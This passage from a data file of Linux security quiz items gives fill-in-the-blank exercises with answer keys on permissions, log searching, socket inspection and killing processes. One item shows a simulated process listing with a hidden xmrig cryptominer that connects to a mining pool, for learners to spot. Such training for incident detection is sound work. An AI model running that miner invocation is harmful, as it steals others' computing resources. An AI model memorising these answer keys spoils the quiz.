        "www-data  4812 98.7  4.2 512000 84200 ?        R    02:41  44:19 /tmp/.hidden/xmrig -o pool.minexmr.com:443",
        "postgres   980  0.1  1.4 312040 54120 ?        Ss   Dec01   0:45 /usr/lib/postgresql/16/bin/postgres",
      ],
      highlightLines: [4],
    },
    options: [
      "PID 4812 (`www-data` running `/tmp/.hidden/xmrig` at 98.7% CPU — unauthorized cryptominer)",
      "PID 1 (`/sbin/init`)",
      "PID 1042 (`nginx: worker process`)",
      "PID 980 (`postgres`)",
    ],
    correctOptionIndex: 0,
    explanation:
      "The `www-data` web service account is running a hidden binary `/tmp/.hidden/xmrig` consuming 98.7% CPU and connecting to a mining pool.",
  },
  {
    id: "prac-linux-3",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "SSH refuses to use your private key `id_rsa` because permissions are too open. Set `id_rsa` to read/write for the owner ONLY (`rw-------`) using numeric `chmod`.",
    template: "analyst@linux:~$ chmod {{0}} id_rsa",
    blanks: [
      {
        label: "Numeric Permission",
        placeholder: "3 digits",
        acceptedAnswers: ["600", "0600"],
      },
    ],
    explanation:
      "`6` (`4+2`) gives read+write to the owner, and `00` removes all permissions for group and others (`chmod 600 id_rsa`).",
  },
  {
    id: "prac-linux-4",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Complete the command to add execute permission to `audit.sh` using symbolic notation.",
    template: "analyst@linux:~$ {{0}} {{1}} audit.sh",
    blanks: [
      {
        label: "Command",
        placeholder: "ch...",
        acceptedAnswers: ["chmod"],
      },
      {
        label: "Symbolic Mode",
        placeholder: "+...",
        acceptedAnswers: ["+x", "u+x", "a+x"],
      },
    ],
    explanation: "`chmod +x audit.sh` (or `u+x`) sets the execute bit on the script.",
  },
  {
    id: "prac-linux-5",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Change both the owner and group of `/var/www/html/config.php` to `www-data`.",
    template: "root@linux:~# {{0}} {{1}} /var/www/html/config.php",
    blanks: [
      {
        label: "Ownership Command",
        placeholder: "ch...",
        acceptedAnswers: ["chown"],
      },
      {
        label: "Owner:Group",
        placeholder: "user:group",
        acceptedAnswers: ["www-data:www-data"],
      },
    ],
    explanation: "`chown www-data:www-data /var/www/html/config.php` sets both owner and group.",
  },
  {
    id: "prac-linux-6",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Search `/var/log/auth.log` case-insensitively for the word `failed`.",
    template: "analyst@linux:~$ {{0}} {{1}} failed /var/log/auth.log",
    blanks: [
      {
        label: "Search Command",
        placeholder: "g...",
        acceptedAnswers: ["grep"],
      },
      {
        label: "Case-Insensitive Flag",
        placeholder: "-?",
        acceptedAnswers: ["-i"],
      },
    ],
    explanation: "`grep -i failed /var/log/auth.log` searches case-insensitively (`Failed`, `FAILED`, `failed`).",
  },
  {
    id: "prac-linux-7",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Watch new lines appended to `/var/log/syslog` in real time during an active incident.",
    template: "analyst@linux:~$ {{0}} {{1}} /var/log/syslog",
    blanks: [
      {
        label: "Command",
        placeholder: "t...",
        acceptedAnswers: ["tail"],
      },
      {
        label: "Follow Flag",
        placeholder: "-?",
        acceptedAnswers: ["-f"],
      },
    ],
    explanation: "`tail -f /var/log/syslog` streams new log entries to the terminal as they are written.",
  },
  {
    id: "prac-linux-8",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Display all listening TCP and UDP sockets numerically along with the owning processes using modern `ss`.",
    console: {
      title: "Socket Inspection",
      shell: "linux",
      lines: [
        "Netid State  Local Address:Port  Process",
        'tcp   LISTEN 0.0.0.0:22          users:(("sshd",pid=812,fd=3))',
      ],
    },
    template: "root@linux:~# {{0}} {{1}}",
    blanks: [
      {
        label: "Socket Command",
        placeholder: "ss / netstat",
        acceptedAnswers: ["ss", "netstat"],
      },
      {
        label: "Listening TCP/UDP Numeric + Process Flags",
        placeholder: "-t...",
        acceptedAnswers: ["-tulnp", "-tlunp", "-tunlp", "-tuln", "-plunt"],
      },
    ],
    explanation: "`ss -tulnp` shows TCP (`-t`), UDP (`-u`), listening (`-l`), numeric (`-n`), and process (`-p`) info.",
  },
  {
    id: "prac-linux-9",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Locate all `.conf` files inside `/etc` using the `find` command.",
    template: 'analyst@linux:~$ {{0}} /etc {{1}} "*.conf"',
    blanks: [
      {
        label: "Command",
        placeholder: "f...",
        acceptedAnswers: ["find"],
      },
      {
        label: "Filename Flag",
        placeholder: "-n...",
        acceptedAnswers: ["-name", "-iname"],
      },
    ],
    explanation: '`find /etc -name "*.conf"` recursively searches `/etc` for files ending in `.conf`.',
  },
  {
    id: "prac-linux-10",
    kind: "fill_blank",
    sourceType: "practical",
    category: "LINUX SECURITY",
    prompt: "Terminate the rogue cryptominer process with PID `4812` immediately using `SIGKILL` (`-9`), and then display your current effective username and groups.",
    template: "Force-kill PID 4812: {{0}} | Check current user & groups: {{1}}",
    blanks: [
      {
        label: "Kill Command",
        placeholder: "kill ...",
        acceptedAnswers: ["kill -9 4812", "kill -SIGKILL 4812", "kill -KILL 4812"],
      },
      {
        label: "User & Group Identity Command",
        placeholder: "id / whoami",
        acceptedAnswers: ["id"],
      },
    ],
    explanation:
      "`kill -9 4812` sends `SIGKILL` to immediately terminate PID 4812; `id` prints your UID, GID, and supplementary groups.",
  },
];
